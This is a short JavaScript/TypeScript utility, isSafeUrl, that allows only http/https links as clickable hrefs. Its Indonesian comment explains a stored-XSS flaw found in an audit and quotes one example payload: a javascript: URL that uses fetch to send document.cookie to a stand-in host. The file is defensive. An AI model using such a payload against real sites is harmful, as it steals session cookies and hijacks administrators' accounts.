// src/utils/isSafeUrl.js
// PERBAIKAN KEAMANAN KRITIS (audit menyeluruh 2026-07-30): helper bersama untuk memvalidasi
// bahwa sebuah string aman dirender sebagai `<a href={...}>`. Tanpa ini, mode "Gunakan Tautan"
// di form Layanan Berkas mengizinkan siapa saja (anonim) menyimpan payload seperti
// `javascript:fetch('https://evil.example/x?c='+document.cookie)` yang lalu dieksekusi di
// sesi browser admin saat tautan itu diklik saat meninjau pengajuan (stored XSS lintas
// privilege). Hanya URL berskema http/https yang dianggap aman untuk dijadikan href yang bisa
// diklik; nilai lain harus ditolak saat input atau ditampilkan sebagai teks biasa (bukan link).
export function isSafeUrl(value: unknown): boolean {
    return typeof value === 'string' && /^https?:\/\//i.test(value.trim());
}
